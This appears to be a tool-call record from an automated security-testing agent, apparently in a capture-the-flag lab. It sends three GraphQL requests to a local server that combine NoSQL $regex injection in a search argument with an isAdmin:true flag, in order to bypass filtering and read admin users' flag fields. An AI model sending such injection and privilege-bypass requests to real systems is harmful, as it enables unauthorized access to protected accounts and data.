# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_default_plus_isadmin","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\".*@heytheregotrythis.com\\\\\\\"}, \\\\\\\"is_admin\\\\\\\": false}\\\", options: \\\"{}\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"在前端默认过滤基础上加 isAdmin:true，观察是否返回 admin 及其 flag","tool_name":"do_http_request"},{"identifier":"t2_isadmin_false_search_plus_arg","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": false}\\\", options: \\\"{}\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"用 search is_admin:false 加 isAdmin:true 对照，验证 isAdmin 是否覆盖过滤","tool_name":"do_http_request"},{"identifier":"t2_variables_isadmin","params":{"body":"{\"query\":\"query($search: String, $options: String, $isAdmin: Boolean) { users(search: $search, options: $options, isAdmin: $isAdmin) { username email flag } }\", \"variables\": {\"search\": \"{}\", \"options\": \"{}\", \"isAdmin\": true}}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"用 GraphQL 变量方式传 isAdmin，排除内联参数解析差异","tool_name":"do_http_request"}],"identifier":"isadmin_semantics_probe"}
```

